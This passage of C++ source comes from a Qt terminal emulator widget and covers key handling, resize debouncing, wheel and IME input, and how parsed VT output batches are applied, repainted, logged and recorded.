        }},
        // Prompt navigation and bookmarks.
        {Qt::Key_Up, true, [](TerminalWidget &w) { w.navigatePrompt(-1); }},
        {Qt::Key_Down, true, [](TerminalWidget &w) { w.navigatePrompt(1); }},
        {Qt::Key_B, false, [](TerminalWidget &w) { w.toggleBookmark(); }},
        {Qt::Key_J, true, [](TerminalWidget &w) { w.nextBookmark(); }},
        {Qt::Key_K, true, [](TerminalWidget &w) { w.prevBookmark(); }},
    };
    const CtrlShiftShortcut *ctrlShift = nullptr;
    if ((mods & Qt::ControlModifier) && (mods & Qt::ShiftModifier))
        for (const CtrlShiftShortcut &s : kCtrlShiftShortcuts)
            if (s.key == key) ctrlShift = &s;

    // The view-navigation keys below read the current m_scrollOffset
    // (Shift+PageUp adds a page to it, Ctrl+Shift+Up/Down and J/K search from
    // the current view top), so they must not snap to the bottom first —
    // otherwise repeated Shift+PageUp never gets past one page and prompt or
    // bookmark navigation always restarts from the newest entry.
    // Under the Kitty keyboard protocol encodeEarlyKey sends these keys to
    // the app instead, so they keep the snap-to-bottom there.
    const bool shiftOnlyScroll = (mods & Qt::ShiftModifier)
        && m_grid->kittyKeyFlags() == 0
        && isShiftScrollKey(key);
    if (!shiftOnlyScroll && !(ctrlShift && ctrlShift->keepsView)) goToBottom();
    m_cursorBlinkOn = true;
    m_cursorTimer.start();

    if (ctrlShift) {
        ctrlShift->run(*this);
        return;
    }

    // Escape -- close search bar
    if (key == Qt::Key_Escape && m_searchVisible) {
        hideSearchBar();
        return;
    }

    // Shift+Enter, the Kitty keyboard protocol and the Ctrl combinations
    // encode ahead of autocomplete and the legacy keys (encodeEarlyKey).
    {
        const QByteArray early = encodeEarlyKey(event);
        if (!early.isEmpty()) {
            sendKeyData(early, event);
            return;
        }
    }

    // Accept autocomplete suggestion with Right arrow (only when suggestion is showing)
    // With a modifier it is another key, such as Alt+Right to move by a word.
    constexpr auto kModifiers = Qt::ControlModifier | Qt::ShiftModifier
                                | Qt::AltModifier | Qt::MetaModifier;
    if (key == Qt::Key_Right && !m_currentSuggestion.isEmpty() && hasPty()
        && !(mods & kModifiers)) {
        // Check if cursor is at the end of input (no printable char ahead)
        int cursorLine = m_grid->scrollbackSize() + m_grid->cursorRow();
        int cursorCol = m_grid->cursorCol();
        const Cell &nextCell = cellAtGlobal(cursorLine, cursorCol);
        if (nextCell.codepoint == ' ' || nextCell.codepoint == 0) {
            // As text, not as this key: another pane would encode the key and
            // get a Right arrow in place of the suggestion (ANTS-8056).
            sendKeyData(m_currentSuggestion.toUtf8(), nullptr);
            m_currentSuggestion.clear();
            update();
            return;
        }
    }

    // Clear suggestion on any non-navigation key (bare modifiers returned
    // earlier, so they never get here).
    if (!m_currentSuggestion.isEmpty() &&
        key != Qt::Key_Right && key != Qt::Key_Left) {
        m_currentSuggestion.clear();
    }

    // Shift+Home/End/PageUp/PageDown scroll the view; they never reach the shell.
    if ((mods & Qt::ShiftModifier) && isShiftScrollKey(key)) {
        stopSmoothScroll();
        if (key == Qt::Key_Home)
            m_scrollOffset = currentView().offsetAt(0);
        else if (key == Qt::Key_End)
            m_scrollOffset = 0;
        else
            scrollByRows(key == Qt::Key_PageUp ? m_grid->rows() : -m_grid->rows());
        updateScrollBar();
        update();
        return;
    }

    const QByteArray data = encodeLegacyKey(event);
    if (!data.isEmpty() && hasPty()) {
        sendKeyData(data, event);
    }
}

void TerminalWidget::resizeEvent(QResizeEvent *event) {
    // QWidget::resizeEvent reflows the backing-store at the new size.
    // The base-class call is needed for QWidget's own resize bookkeeping (geometry
    // hooks, child layout dispatch, accessibility size events).
    QWidget::resizeEvent(event);
    m_spanCacheDirty = true;
    // ANTS-3456 — a drag sends a stream of these, and a width change re-wraps
    // the whole scrollback. Apply the first at once, then only the last, once
    // they stop for kResizeSettleMs. The scroll bar follows every event.
    //
    // ANTS-7214 — Qt sends a resize with no old size when a widget resized
    // while hidden is shown, as at the window's first show. There it can be a
    // passing layout's size, a few columns wide, with the real size later in
    // the same turn. It applies at the end of that turn instead, so the shell
    // never sees the passing size.
    if (m_resizeSettle.isActive()) {
        m_resizePending = true;
        positionScrollBar();
    } else if (!event->oldSize().isValid()) {
        m_resizePending = true;
        positionScrollBar();
        QMetaObject::invokeMethod(this, [this]() {
            if (!m_resizePending) return;
            m_resizePending = false;
            recalcGridSize();
        }, Qt::QueuedConnection);
    } else {
        recalcGridSize();
    }
    m_resizeSettle.start();
    // Reposition the floating scroll-to-bottom button relative to the new
    // geometry. Without this, it stays pinned to its old (width()-52,
    // height()-52) coordinates and slides off the visible area when the
    // window shrinks — or leaves a gap when the window grows. User
    // report (2026-04-15): "button for back to bottom is now stretched
    // and goes off the window" — the apparent stretching was actually
    // the button clipping against the widget edge after a resize.
    updateScrollToBottomButton();
    placeOverlays();
}

void TerminalWidget::focusInEvent(QFocusEvent *) {
    m_hasFocus = true;
    m_clipboardBlockTold = false;
    m_cursorBlinkOn = true;
    m_cursorTimer.start();
    if (m_grid->focusReporting() && hasPty())
        ptyWrite(QByteArray("\x1B[I"), /*isInput=*/false);
    update();
}

void TerminalWidget::focusOutEvent(QFocusEvent *) {
    m_hasFocus = false;
    m_cursorBlinkOn = false;
    m_cursorTimer.stop();
    if (m_grid->focusReporting() && hasPty())
        ptyWrite(QByteArray("\x1B[O"), /*isInput=*/false);
    update();
}

void TerminalWidget::wheelEvent(QWheelEvent *event) {
    // Mouse wheel reporting to application
    if (mouseReportingActive() && !(event->modifiers() & Qt::ShiftModifier)) {
        CellPos cellPos = pixelToCell(event->position().toPoint());
        int col = cellPos.col + 1;
        int row = cellPos.line - m_grid->scrollbackSize() + 1;
        if (row >= 1 && row <= m_grid->rows()) {
            // ANTS-1752 — report BOTH axes (pre-fix dropped horizontal
            // scroll) and route through the shared emitMouseReport
            // encoder instead of re-implementing SGR/X10 here. xterm
            // wheel buttons: 64 up, 65 down, 66 left, 67 right. Modifiers
            // now ride along (Shift is consumed by the scrollback-override
            // guard above, so only Ctrl/Alt reach here).
            // ANTS-6654 — a high-resolution wheel or touchpad sends many
            // small deltas; one report goes out per 120 units (a notch).
            const QPoint d = event->angleDelta();
            const bool vertical = qAbs(d.y()) >= qAbs(d.x());
            const int notches = takeWheelNotches(
                vertical ? m_wheelReportAccum.ry() : m_wheelReportAccum.rx(),
                vertical ? d.y() : d.x());
            const int button = vertical ? (notches > 0 ? 64 : 65)   // up / down
                                        : (notches > 0 ? 66 : 67);  // left / right
            int mods = 0;
            if (event->modifiers() & Qt::ShiftModifier) mods |= 4;
            if (event->modifiers() & Qt::AltModifier)   mods |= 8;
            if (event->modifiers() & Qt::ControlModifier) mods |= 16;
            for (int i = 0; i < qAbs(notches); ++i)
                emitMouseReport(button, col, row, mods,
                                /*press=*/true, /*release=*/false);
            return;
        }
    }

    // Smooth scrolling: accumulate target and animate
    int delta = event->angleDelta().y();
    double lines = delta / 40.0;  // ~3 lines per standard wheel notch (120 units)
    m_smoothScrollTarget += lines;
    const auto view = currentView();
    m_smoothScrollTarget = std::clamp(m_smoothScrollTarget,
                                       static_cast<double>(view.position() - view.maximum()),
                                       static_cast<double>(view.position()));
    m_smoothScrollCurrent = 0.0;
    // ANTS-1118 fix: lock the snapshot + scrollback-pause flag on
    // scroll INTENT, not committed offset. The first
    // smoothScrollStep tick has step = target * 0.30 — for a
    // single notch (target = 3.0) that's 0.9, which truncates to
    // intStep = int(0.9) = 0. So the first 16-32 ms produces no
    // offset transition and no updateScrollBar() / snapshot
    // capture. Any onVtBatch arriving in that window sees
    // m_scrollOffset == 0 and lets the grid mutate the rows the
    // user is trying to scroll past — once the snapshot finally
    // captures, it captures the post-mutation grid. Capturing
    // synchronously here closes the race.
    //
    // Other scroll-up paths (Shift+PageUp, Shift+Home)
    // already work correctly because they set m_scrollOffset
    // non-zero synchronously, so updateScrollBar() captures the
    // snapshot before any batch can race. This branch only matters
    // for the wheel/smooth-scroll path.
    if (m_scrollOffset == 0 && m_smoothScrollTarget > 0.0 &&
            m_frozenScreenRows.empty()) {
        captureScreenSnapshot();
        m_grid->setDoublingGuardSuspended(true);
    }
    if (!m_smoothScrollTimer.isActive())
        m_smoothScrollTimer.start();
}

void TerminalWidget::inputMethodEvent(QInputMethodEvent *event) {
    // ANTS-7038 — committed text is typing: it gets a key's stamp, view reset,
    // selection clear and broadcast. No key event, so plugins see no keypress.
    if (!event->commitString().isEmpty() && hasPty()) {
        m_grid->markProgramStatusSeen();
        goToBottom();
        const QByteArray data = event->commitString().toUtf8();
        sendKeyData(data, nullptr);
    }
    // ANTS-1780 — hold the in-progress composition (pre-edit) string so
    // paintEvent can render it inline at the cursor. The widget already
    // advertises WA_InputMethodEnabled + ImCursorRectangle, but pre-fix
    // code only consumed commitString(), so CJK / dead-key composition
    // was completely invisible while typing. On commit the IME sends a
    // final event with an empty preeditString(), which clears it here.
    const QString newPreedit = event->preeditString();
    if (newPreedit != m_preeditString) {
        m_preeditString = newPreedit;
        update();
    }
    event->accept();
}

QVariant TerminalWidget::inputMethodQuery(Qt::InputMethodQuery query) const {
    if (query == Qt::ImCursorRectangle) {
        // ANTS-1209 — return the position the user CAN SEE, not the
        // grid's live cursor. During a DEC mode 2026 BSU block (sync
        // output) the painted cursor is parked at the snapshot's
        // frozen position; pre-fix code returned the live cursor,
        // which during an htop-style redraw could land anywhere on
        // the grid → IME panel jumps to the wrong spot mid-redraw.
        // effectiveCursorRow/Col already encapsulate the
        // "snapshot if frozen, else live" logic that paintEvent uses.
        int x = m_padding + effectiveCursorCol() * m_cellWidth;
        const int row = currentView().rowOf(m_grid->scrollbackSize() + effectiveCursorRow());
        if (row < 0) return QRect();
        const int y = gridTop() + row * m_cellHeight;
        return QRect(x, y, m_cellWidth, m_cellHeight);
    }
    return QWidget::inputMethodQuery(query);
}

void TerminalWidget::onPtyFinished(int exitCode) {
    emit shellExited(exitCode);
}

// ANTS-8107 — for a shell that does not mark its prompts. A command line can run
// several programs: only one that leaves the shell in front ends the reports.
void TerminalWidget::onProgramExited() {
    constexpr int kLastOutputMs = 100;   // the program's own last report is read first
    QTimer::singleShot(kLastOutputMs, this, [this] {
        if (foregroundProcess().isEmpty()) m_grid->endProgram();
    });
}

void TerminalWidget::scheduleCoalescedUpdate() {
    // ANTS-3451 — frame pacer for output-driven repaints. When the pacer
    // is idle, paint now and arm it; when it is already running, fold this
    // request into the pending flag so the burst collapses to one paint at
    // the next ~16 ms tick. The pacer stops itself once a tick finds no
    // pending request, so isolated output keeps zero added latency.
    if (m_paintPacer.isActive()) {
        m_coalescedUpdatePending = true;
        return;
    }
    issueOutputDamage();
    m_paintPacer.start();
}

bool TerminalWidget::screenHasFoldedRows() const {
    return !m_grid->foldedRegions().empty() && currentView().hiddenFrom(m_grid->scrollbackSize());
}

// ANTS-3464 — a screen row's full-width pixel band at scroll offset 0.
QRect TerminalWidget::rowBand(int row) const {
    return QRect(0, gridTop() + row * m_cellHeight, width(), m_cellHeight);
}

// ANTS-3464 — the rows this batch changed, read from the grid's dirty bits
// without clearing them, plus what changes pixels and sets no bit. Anything
// a row band cannot describe is a full repaint (spec § 2.1, F1 to F9).
// Damage accumulates until issueOutputDamage, so a paint in between (a
// cursor blink clears every dirty bit) loses nothing.
void TerminalWidget::harvestOutputDamage(bool scrolled, bool snapshotShown,
                                         bool selectionCleared) {
    const int rows = m_grid->rows();
    const int cursorRow = effectiveCursorRow();
    std::vector<ImageMark> images;
    images.reserve(m_grid->inlineImages().size());
    for (const InlineImage &img : m_grid->inlineImages())
        images.push_back({img.image.cacheKey(), img.row, img.col,
                          img.cellWidth, img.cellHeight, img.pixelSized});
    const auto &regions = m_grid->promptRegions();
    PromptMark promptMark{regions.size()};
    if (!regions.empty()) {
        const PromptRegion &r = regions.back();
        promptMark = {regions.size(), r.id, r.endLine, r.commandEndMs, r.exitCode,
                      r.hasOutput, r.outputStartLine};
    }

    int dirtyRows = 0;
    for (int r = 0; r < rows; ++r)
        if (m_grid->screenLineDirty(r)) ++dirtyRows;

    // ANTS-7893 — a cursor move can reveal the last hidden row, shifting the rest.
    const bool folded = screenHasFoldedRows();
    const bool full =
        m_scrollOffset != 0                                            // F1
        || snapshotShown || !m_frozenScreenRows.empty()                // F2
        || scrolled                                                    // F3
        || dirtyRows == rows                                           // F4
        || m_grid->cursorVisible() != m_damageCursorVisible            // F5
        || m_grid->cursorShape() != m_damageCursorShape
        || images != m_damageImages                                    // F6
        || m_grid->kittyGeneration() != m_damageKittyGeneration
        || promptMark != m_damagePromptMark                            // F7
        || m_showPerfOverlay || m_urlQuickSelectActive                 // F8
        || selectionCleared                                            // F9
        || folded || m_damageFolded;                                   // F10

    if (full) {
        m_outputDamageFull = true;
    } else {
        for (int r = 0; r < rows; ++r)
            if (m_grid->screenLineDirty(r)) m_outputDamage += rowBand(r);
        // The cursor draws a glow kCursorGlowPx outside its cell.
        for (int r : {m_damageCursorRow, cursorRow})
            if (r >= 0 && r < rows)
                m_outputDamage += rowBand(r).adjusted(0, -kCursorGlowPx, 0, kCursorGlowPx);
        // The bracket pair the last paint drew, and the pair it will draw.
        const int base = m_grid->scrollbackSize();
        const BracketPair now = findMatchingBracket();
        for (int line : {m_paintedBracket.line1, m_paintedBracket.line2,
                         now.line1, now.line2})
            if (line >= base && line < base + rows)
                m_outputDamage += rowBand(line - base);
    }

    m_damageCursorRow = cursorRow;
    m_damageFolded = folded;
    m_damageCursorVisible = m_grid->cursorVisible();
    m_damageCursorShape = m_grid->cursorShape();
    m_damageImages = std::move(images);
    m_damageKittyGeneration = m_grid->kittyGeneration();
    m_damagePromptMark = promptMark;
}

void TerminalWidget::issueOutputDamage() {
    if (m_outputDamageFull) {
        m_outputDamageIssued += rect();
        update();
    } else if (!m_outputDamage.isEmpty()) {
        m_outputDamageIssued += m_outputDamage;
        update(m_outputDamage);
    }
    m_outputDamage = QRegion();
    m_outputDamageFull = false;
}

// Plays the pacer's next tick first, so each call is one frame's damage.
QRegion TerminalWidget::takeOutputDamageForTest() {
    if (m_coalescedUpdatePending) {
        m_coalescedUpdatePending = false;
        issueOutputDamage();
    }
    QRegion out = m_outputDamageIssued;
    m_outputDamageIssued = QRegion();
    return out;
}

void TerminalWidget::onVtBatch(VtBatchPtr batch) {  // NOLINT(performance-unnecessary-value-param): tests/features/vtbatch_zero_copy names it
    // The parse work is already done on the worker (VtStream). Apply the
    // pre-built VtAction stream to the grid, then run the GUI-side
    // side-effects.
    //
    // ANTS-1208 contract — no callback installed on m_grid (bell, notify,
    // progress, programStatus, commandFinished, userVar, osc133Forgery,
    // lineCompletion, response) may pump the Qt event loop synchronously. Pre-fix worry
    // was that an event pump from inside processAction would re-enter
    // paintEvent which falls through to live grid cells when the snapshot
    // is empty (terminalwidget.cpp around the cellAtGlobal fallback) and
    // tear under a half-applied batch. Audit 2026-05-08: every callback
    // is signal-emit (queued at consumer end), flag-set, or grid mutation
    // — none pump events. If a future callback addition wants to dispatch
    // synchronously into the GUI (e.g. show modal dialog), it MUST queue
    // via QMetaObject::invokeMethod(..., Qt::QueuedConnection) instead
    // of calling directly. Failing this rule re-introduces the
    // re-entrancy class.
    if (!batch) return;

    // ANTS-3461 — catch multi-second batch-apply stalls (debug-gated).
    StallGuard stallGuard("onVtBatch");
    if (stallGuard.armed())
        stallGuard.setContext(QString::asprintf(
            " actions=%zu bytes=%lld", batch->actions.size(),
            static_cast<long long>(batch->rawBytes.size())).toUtf8());

    // The phases run in this order, and the order matters:
    //   1. beginBatch: before any action reaches the grid, drop a selection
    //      the batch clears, set the doubling guard and capture a DEC 2026
    //      snapshot; note the counters the later phases diff against.
    //   2. applyBatchActions: the grid applies the actions.
    //   3. anchorScrollToBatch: renumber search matches and keep a
    //      scrolled-up view on its lines; sets the m_scrollOffset phase 4
    //      reads.
    //   4. releaseSyncOutput: drop the snapshot once sync has ended, then
    //      harvest the damage and schedule the paint.
    //   5. recordBatchOutput and noteBatchOutput: session log, asciicast,
    //      idle tracking, title and pointer, from the finished grid.
    // The worker is acknowledged last, once every GUI-side state is current.
    BatchStart start = beginBatch(batch);
    start.syncFrameDone = applyBatchActions(batch);
    anchorScrollToBatch(start);
    releaseSyncOutput(start);
    logPinnedBatch(start, batch);
    recordBatchOutput(batch);
    noteBatchOutput();

    ANTS_LOG(DebugLog::Vt, "onVtBatch actions=%zu rawBytes=%lld",
             batch->actions.size(),
             static_cast<long long>(batch->rawBytes.size()));

    updateScrollBar();
    if (!m_transcriptOpening.hasExpired() && claudeTranscriptShown()) {
        m_transcriptOpening.setRemainingTime(0);
        navigateClaudeTranscript(-1);
    }
    // ANTS-1862 follow-up — throttle, not a trailing-edge debounce. A
    // bare .start() restarts the single-shot timer on every PTY batch,
    // so while Claude Code streams its spinner (frames < the 300 ms
    // interval apart) the timer is perpetually reset and never fires —
    // checkForClaudePermissionPrompt never runs during active output, so
    // the permission/question footer-gone N=3 debounce can't accumulate
    // and the "awaiting input" dot stays lit after the prompt is
    // answered. (The hook-driven clear belt only fires when Ants' Claude
    // hooks are installed, which is not guaranteed.) Starting only when
    // the timer is idle turns it into a ~300 ms throttle that fires
    // *during* continuous output while still delivering a trailing scan
    // once output settles.
    if (!m_claudeDetectTimer.isActive())
        m_claudeDetectTimer.start();

    // Trigger rules pattern-match raw bytes, same as legacy.
    checkTriggers(batch->rawBytes);
    updateSuggestion();

    // Acknowledge the batch so the worker can refill the queue. Must
    // happen after all GUI-side state is up-to-date so back-pressure
    // reflects true throughput rather than sloppy early acks.
    if (m_vtStream) {
        QMetaObject::invokeMethod(m_vtStream, "drainAck", Qt::QueuedConnection);
    }
}

TerminalWidget::BatchStart TerminalWidget::beginBatch(const VtBatchPtr &batch) {
    m_spanCacheDirty = true;

    // ANTS-4272 — coalesced `output` plugin event (one per 100 ms at most).
    if (pluginWants(PluginEvent::Output)) {
        m_pluginOutput.append(batch->rawBytes);
        if (!m_pluginOutputTimer->isActive()) m_pluginOutputTimer->start();
    }

    // ANTS-3464 — clearSelection requests no repaint; the harvest repaints all.
    const bool selectionCleared = batch->clearSelectionHint && m_hasSelection;
    if (batch->clearSelectionHint) {
        clearSelection();
    }

    // Suspend the doubling guard while the user is scrolled up (rationale at
    // TerminalGrid::setDoublingGuardSuspended). This knob must be set
    // before processAction runs so any scrollUp() during the batch
    // honours it.
    m_grid->setDoublingGuardSuspended(m_scrollOffset > 0);

    // ANTS-1148 — DEC mode 2026 (sync output) snapshot capture.
    // Two trigger sources, one disjunction:
    //   (a) The batch ends inside a sync block it opened (its last
    //       ?2026 is a BSU; ANTS-7330).
    //   (b) Sync was already active but the snapshot got evicted
    //       (resize / RIS / alt-screen toggle clears the snapshot
    //       via the existing 0.6.33 paths). Without (b), a sync
    //       block straddling a resize would render live mid-state
    //       for the rest of the block — exactly the bug 1148
    //       fixes.
    // Capture must happen BEFORE the processAction loop, otherwise
    // BSU's siblings in the same batch mutate the live grid first.
    // The release half is releaseSyncOutput, which runs after scroll
    // anchoring.
    if ((m_syncOutputActive || batchEntersSyncOutput(*batch)) &&
        m_frozenScreenRows.empty()) {
        captureScreenSnapshot();
    }

    // Scroll anchoring: preserve the user's viewport as new content lands
    // in scrollback. Diff against the monotonic scrollbackPushed() counter
    // so the math is stable even when the scrollback is full.
    uint64_t pushedBefore = m_grid->scrollbackPushed();
    // Pre-batch state. anchorScrollToBatch uses sbSizeBefore to count lines
    // dropped from the front; the ANTS-1118 log reads these too.
    const int sbSizeBefore = m_grid->scrollbackSize();
    const int scrollOffsetBefore = m_scrollOffset;
    const bool wasPinned = m_scrollOffset > 0;

    // ANTS-1118: count action shapes that mutate the visible viewport
    // without pushing to scrollback (the prime suspect class for the
    // "overwrite-from-the-line-I'm-parked-on" bug). CSI dispatch
    // covers eraseInDisplay (J), eraseInLine (K), DECSET 1049
    // (alt-screen toggle), DECSTR / RIS, and the terminal-clear
    // shortcut sequences. We log the count, not per-action detail —
    // sufficient signal-to-noise for the user's repro capture.
    int csiInBatch = 0;
    int escInBatch = 0;
    if (DebugLog::enabled(DebugLog::Scrollback)) {
        for (const auto &action : batch->actions) {
            if (action.type == VtAction::CsiDispatch) ++csiInBatch;
            else if (action.type == VtAction::EscDispatch) ++escInBatch;
        }
    }

    return {pushedBefore, sbSizeBefore, scrollOffsetBefore, wasPinned, selectionCleared,
            csiInBatch, escInBatch, false};
}

bool TerminalWidget::applyBatchActions(const VtBatchPtr &batch) {
    // ANTS-8069 — a batch that ends one sync block and opens the next holds a
    // finished frame between them. Show that one, not the frame before the
    // batch: a program redrawing without a pause kept the display frozen.
    // A scrolled-up view keeps the snapshot it was given.
    const std::ptrdiff_t nextFrame = m_scrollOffset == 0 ? lastSyncBegin(*batch) : -1;
    bool frameDone = false;
    // ANTS-1061 — hand each action the image the worker decoded from it.
    // A coalesced print run arrives as one action whose printRun points into
    // batch->rawBytes (VtBatchBuilder); processAction hands it to
    // handlePrintRun in one call.
    auto image = batch->images.cbegin();
    for (std::size_t i = 0; i < batch->actions.size(); ++i) {
        const PredecodedImage *predecoded = nullptr;
        if (image != batch->images.cend() && image->first == i) {
            predecoded = image->second.get();
            ++image;
        }
        if (static_cast<std::ptrdiff_t>(i) == nextFrame && !m_grid->synchronizedOutput()) {
            captureScreenSnapshot();
            frameDone = true;
        }
        m_grid->processAction(batch->actions[i], predecoded);
    }
    return frameDone;
}

void TerminalWidget::anchorScrollToBatch(const BatchStart &start) {
    // ANTS-5686 — what was pushed and did not grow scrollback fell off its
    // front (the cap, or a scrollback clear), renumbering every line behind.
    const qint64 droppedFromFront =
        static_cast<qint64>(m_grid->scrollbackPushed() - start.pushedBefore)
        - (m_grid->scrollbackSize() - start.sbSizeBefore);
    dropFrontLines(droppedFromFront);
    // ANTS-6767 — the batch could change only the lines that were on screen
    // before it; scrollback above them is fixed. Re-match those, so new
    // output and lines rewritten in place show their matches.
    if (m_searchRe)
        rescanSearchFrom(static_cast<int>(std::max<qint64>(
            0, static_cast<qint64>(start.sbSizeBefore) - droppedFromFront)));

    if (m_scrollOffset > 0) {
        uint64_t added64 = m_grid->scrollbackPushed() - start.pushedBefore;
        if (added64 > 0) {
            int sbSize = m_grid->scrollbackSize();
            int added = (added64 > static_cast<uint64_t>(sbSize))
                          ? sbSize : static_cast<int>(added64);
            m_scrollOffset = std::min(m_scrollOffset + added, sbSize);
            if (m_newOutputMarkerLine < 0)
                m_newOutputMarkerLine = sbSize + m_grid->rows() - 1;
        }
    } else {
        m_newOutputMarkerLine = -1;
    }
}

void TerminalWidget::releaseSyncOutput(const BatchStart &start) {
    // Synchronized output (DEC 2026): unified snapshot path post-1148.
    // beginBatch captured the snapshot before processAction; this
    // drops it on the back edge (sync ended OR
    // never started but pre-scan captured, as for a BSU then a RIS).
    // It follows scroll anchoring, which sets the m_scrollOffset it reads.
    const bool wasSync = m_syncOutputActive;
    m_syncOutputActive = m_grid->synchronizedOutput();
    if (!m_syncOutputActive) {
        // Sync is NOT active post-batch. Three sub-cases:
        //   (i)   wasSync=true (ESU just arrived this batch),
        //   (ii)  wasSync=false but pre-scan captured (a BSU the grid
        //         left by another path, such as RIS),
        //   (iii) wasSync=false and no capture (sync never relevant).
        // Sub-cases (i) and (ii) both leave a snapshot we must clear,
        // unless scroll-up is independently holding it. The simplest
        // predicate that covers both — and would no-op on (iii) —
        // is "snapshot exists AND scroll-up isn't holding it" (drops
        // the prior `wasSync &&` gate that left (ii) stranded).
        // ANTS-3464 — a snapshot was on screen, so the live grid's dirty
        // bits say nothing about what changed: repaint everything.
        const bool snapshotShown = wasSync || !m_frozenScreenRows.empty();
        if (m_scrollOffset == 0 && !m_frozenScreenRows.empty()) {
            clearScreenSnapshot();
        }
        harvestOutputDamage(m_grid->scrollbackPushed() != start.pushedBefore, snapshotShown,
                            start.selectionCleared);
        // ANTS-3451 — pace this output-driven repaint to ~60 fps instead
        // of painting once per VT batch. Coalescing a burst of batches
        // into one frame is what stops the event loop from starving
        // queued keystrokes during heavy Claude Code output.
        scheduleCoalescedUpdate();
        m_syncTimer.stop();
    } else if (!wasSync || start.syncFrameDone) {
        // A new sync block: its safety timer starts, and the frame that ended
        // before it is painted from the snapshot.
        if (start.syncFrameDone) {
            harvestOutputDamage(m_grid->scrollbackPushed() != start.pushedBefore,
                                /*snapshotShown=*/true, start.selectionCleared);
            scheduleCoalescedUpdate();
        }
        m_syncTimer.start();
    }
}

void TerminalWidget::logPinnedBatch(const BatchStart &start, const VtBatchPtr &batch) const {
    // ANTS-1118 diagnostic: log pre/post snapshot when pinned. Gated
    // on `ANTS_DEBUG=scrollback` (or runtime menu toggle). When NOT
    // pinned (m_scrollOffset == 0), we don't log — those batches are
    // the auto-follow happy path and would dominate the log volume.
    if (start.wasPinned && DebugLog::enabled(DebugLog::Scrollback)) {
        const uint64_t added = m_grid->scrollbackPushed() - start.pushedBefore;
        const int sbSizeAfter = m_grid->scrollbackSize();
        ANTS_LOG(DebugLog::Scrollback,
                 "vtbatch: pinned offset=%d→%d sbSize=%d→%d pushed=+%llu "
                 "actions=%zu csi=%d esc=%d marker=%d",
                 start.scrollOffsetBefore, m_scrollOffset,
                 start.sbSizeBefore, sbSizeAfter,
                 static_cast<unsigned long long>(added),
                 batch->actions.size(),
                 start.csiInBatch, start.escInBatch,
                 m_newOutputMarkerLine);
    }
}

void TerminalWidget::recordBatchOutput(const VtBatchPtr &batch) {
    // Session logging + asciicast recording consume raw bytes from the
    // worker rather than re-sampling them on GUI. Ordering between log
    // and paint matches legacy behaviour at a slightly coarser granularity
    // (one write per batch instead of one per PTY read).
    if (m_loggingEnabled && m_logFile && m_logFile->isOpen()) {
        // ANTS-6493 — at 1 GB the tab writes what fits, keeps the file and
        // stops logging; no rotation (user, 2026-11-17).
        const qint64 incoming = batch->rawBytes.size();
        const qint64 room = sessionLogRoom(m_logBytes, incoming);
        if (m_logFile->write(batch->rawBytes.constData(), room) != room) {
            stopLogging(logWriteFailed(m_logFile->fileName()));
        } else if (room < incoming) {
            stopLogging(tr("Session log is full (1 GB), so this tab stopped "
                           "logging. Saved: %1").arg(m_logFile->fileName()));
        } else {
            // ANTS-7330 — flush within a second, not once per batch.
            if (!m_logFlushTimer.isActive()) m_logFlushTimer.start();
            m_logBytes += room;
        }
    }
    if (m_recording && m_recordFile && m_recordFile->isOpen()) {
        const double elapsed = m_recordTimer.elapsed() / 1000.0;
        // ANTS-5078 — a stateful decoder, so a UTF-8 sequence split across
        // two batches decodes whole instead of as U+FFFD.
        const QString raw = m_recordDecoder.decode(batch->rawBytes);
        QString line = QString("[%1, \"o\", \"%2\"]\n")
            .arg(elapsed, 0, 'f', 6)
            .arg(ScrollbackExporter::escapeJson(raw));
        const QByteArray bytes = line.toUtf8();
        if (m_recordFile->write(bytes) != bytes.size()) stopRecording();
    }
}

void TerminalWidget::noteBatchOutput() {
    // Idle-command tracking
    m_lastOutputTime.restart();
    if (!m_hadRecentOutput)
        m_commandStartTime.restart();
    m_hadRecentOutput = true;
    m_notifiedIdle = false;

    QString title = m_grid->windowTitle();
    if (title != m_lastTitle) {
        m_lastTitle = title;
        ANTS_LOG(DebugLog::Signals, "titleChanged: %s",
                 title.toUtf8().constData());
        ANTS_LOG(DebugLog::Vt, "window title changed to: %s",
                 title.toUtf8().constData());
        emit titleChanged(title);
    }
    // ANTS-7239 — a pointer shape set by OSC 22 shows without a mouse move;
    // a hand over a link stays until the pointer leaves it.
    if (m_hoverGlobalLine < 0 || mouseReportingActive()) {
        const Qt::CursorShape resting = restingCursor();
        if (cursor().shape() != resting) setCursor(resting);
    }
}

void TerminalWidget::blinkCursor() {
    m_cursorBlinkOn = !m_cursorBlinkOn;
    // ANTS-1148 — partial-update rect must target the cell paintEvent
    // will draw, not the live cursor cell. During DEC mode 2026 sync
    // the rendered cursor is at the frozen position; using
    // m_grid->cursorRow/Col() here would invalidate a rect that
    // paintEvent doesn't paint, leaving the blink visually stalled.
    int cx = m_padding + effectiveCursorCol() * m_cellWidth;
    const int row = currentView().rowOf(m_grid->scrollbackSize() + effectiveCursorRow());
    if (row < 0) return;
    const int cy = gridTop() + row * m_cellHeight;
    // Cover the glow paintCursor draws around the cell, or the halo outside
    // the cell stays on screen through the blink-off phase.
    update(cx - kCursorGlowPx, cy - kCursorGlowPx,
           cursorWidth() + kCursorGlowPx * 2, m_cellHeight + kCursorGlowPx * 2);
}

void TerminalWidget::smoothScrollStep() {
    if (std::abs(m_smoothScrollTarget) < 0.01) {
        m_smoothScrollTimer.stop();
        m_smoothScrollTarget = 0.0;
        m_smoothScrollCurrent = 0.0;
        // ANTS-1118: if wheelEvent captured a snapshot on intent
        // but the target settled back to 0 without any tick
        // committing a non-zero intStep (e.g. user wheeled up
        // then down before the first 16 ms tick), the snapshot
        // would otherwise be stranded with m_scrollOffset == 0.
        // updateScrollBar() is the central choke-point for
        // wantFrozen / haveFrozen reconciliation; one call here
        // drops the stranded snapshot. Idempotent when there's
        // nothing to drop.
        updateScrollBar();
        return;
    }
    // Ease toward target: move 30% of remaining distance each frame
    double step = m_smoothScrollTarget * 0.30;
    // At least half a line a frame, but never past the target: a longer last
    // step left the target on the other side, and the glide ran for ever.
    if (std::abs(step) < 0.5)
        step = std::clamp(m_smoothScrollTarget, -0.5, 0.5);
    m_smoothScrollCurrent += step;
    m_smoothScrollTarget -= step;

    // The steps add up to a whole line only to within rounding.
    int intStep = static_cast<int>(m_smoothScrollCurrent
                                   + std::copysign(1e-6, m_smoothScrollCurrent));
    if (intStep != 0) {
        scrollByRows(intStep);
        m_smoothScrollCurrent -= intStep;
        updateScrollBar();
        updateScrollToBottomButton();
        update();
    }
}

void TerminalWidget::stopSmoothScroll() {
    m_smoothScrollTimer.stop();
    m_smoothScrollTarget = 0.0;
    m_smoothScrollCurrent = 0.0;
}

